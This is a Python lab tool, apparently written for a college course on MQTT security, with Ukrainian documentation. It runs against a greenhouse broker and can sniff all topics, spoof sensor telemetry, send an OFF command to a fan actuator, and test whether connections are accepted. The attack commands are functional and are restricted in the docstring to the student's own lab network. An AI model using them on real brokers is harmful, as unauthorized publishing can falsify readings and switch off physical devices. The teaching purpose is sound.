#!/usr/bin/env python3
"""Інструмент для практичної роботи 6 (безпека MQTT). Потрібен пакет paho-mqtt.

Команди (використовувати лише у власній лабораторній мережі):
  sniff  - підписатися на всі теми (#) і виводити перехоплені повідомлення
  spoof  - надіслати фальшиві дані від імені сенсора
  kill   - надіслати команду вимкнення виконавчому пристрою
  check  - спроба підключення з поточними параметрами, вивід коду результату

Приклади:
  python mqtt_tool.py sniff --host 127.0.0.1 --port 1883
  python mqtt_tool.py spoof --host 127.0.0.1 --value 99.9
  python mqtt_tool.py kill  --host 127.0.0.1
  python mqtt_tool.py check --host 127.0.0.1 --port 1883 --user sensor01 --password-env MQTT_PASS
  python mqtt_tool.py check --host localhost --port 8883 --cafile certs/ca.crt --user sensor01 --password-env MQTT_PASS

Пароль передається через змінну оточення (--password-env), а не аргументом командного рядка.
"""
import argparse
import os
import ssl
import sys
import time

import paho.mqtt.client as mqtt

BASE = "college/alk43/greenhouse"


def make_client(args, client_id):
    """Створює клієнт paho-mqtt, сумісний з версіями 1.x і 2.x."""
    try:
        client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id=client_id)
    except AttributeError:
        client = mqtt.Client(client_id=client_id)
    if args.user:
        password = os.environ.get(args.password_env, "") if args.password_env else None
        client.username_pw_set(args.user, password)
    if args.cafile:
        client.tls_set(ca_certs=args.cafile, tls_version=ssl.PROTOCOL_TLS_CLIENT)
    return client


def rc_value(reason_code):
    """Повертає код результату підключення як ціле число (paho 1.x і 2.x)."""
    return getattr(reason_code, "value", reason_code)


def connect(client, args):
    client.connect(args.host, args.port, keepalive=30)


def cmd_sniff(args):
    client = make_client(args, "sniffer")

    def on_connect(c, userdata, flags, reason_code, properties=None):
        print(f"[sniff] connect, код: {reason_code}", flush=True)
        if rc_value(reason_code) == 0:
            c.subscribe("#")

    def on_message(c, userdata, msg):
        stamp = time.strftime("%H:%M:%S")
        print(f"{stamp} {msg.topic} {msg.payload.decode(errors='replace')}", flush=True)

    client.on_connect = on_connect
    client.on_message = on_message
    connect(client, args)
    try:
        client.loop_forever()
    except KeyboardInterrupt:
        print("\n[sniff] зупинено")


def publish_once(args, topic, payload, client_id):
    client = make_client(args, client_id)
    connect(client, args)
    client.loop_start()
    info = client.publish(topic, payload, qos=1)
    info.wait_for_publish(timeout=5)
    client.loop_stop()
    client.disconnect()
    print(f"[{client_id}] {topic} <- {payload} (опубліковано: {info.is_published()})")


def cmd_spoof(args):
    publish_once(args, f"{BASE}/telemetry", f'{{"temp": {args.value}}}', "fake-sensor")


def cmd_kill(args):
    publish_once(args, f"{BASE}/cmd/fan", "OFF", "attacker")


def cmd_check(args):
    client = make_client(args, "check")
    result = {}

    def on_connect(c, userdata, flags, reason_code, properties=None):
        result["rc"] = reason_code
        c.disconnect()

    client.on_connect = on_connect
    try:
        connect(client, args)
        client.loop_start()
        deadline = time.time() + 5
        while "rc" not in result and time.time() < deadline:
            time.sleep(0.1)
        client.loop_stop()
    except (OSError, ssl.SSLError) as err:
        print(f"[check] помилка підключення: {err}")
        return 2
    if "rc" not in result:
        print("[check] відповіді брокера не отримано")
        return 2
    ok = rc_value(result["rc"]) == 0
    print(f"[check] результат: {result['rc']} ({'доступ дозволено' if ok else 'доступ заборонено'})")
    return 0 if ok else 1


def build_parser():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("command", choices=["sniff", "spoof", "kill", "check"])
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=1883)
    parser.add_argument("--user")
    parser.add_argument("--password-env", help="ім'я змінної оточення з паролем")
    parser.add_argument("--cafile", help="сертифікат CA для TLS (порт 8883)")
    parser.add_argument("--value", default="99.9", help="фальшиве значення температури для spoof")
    return parser


def main():
    args = build_parser().parse_args()
    handlers = {"sniff": cmd_sniff, "spoof": cmd_spoof, "kill": cmd_kill, "check": cmd_check}
    sys.exit(handlers[args.command](args) or 0)


if __name__ == "__main__":
    main()
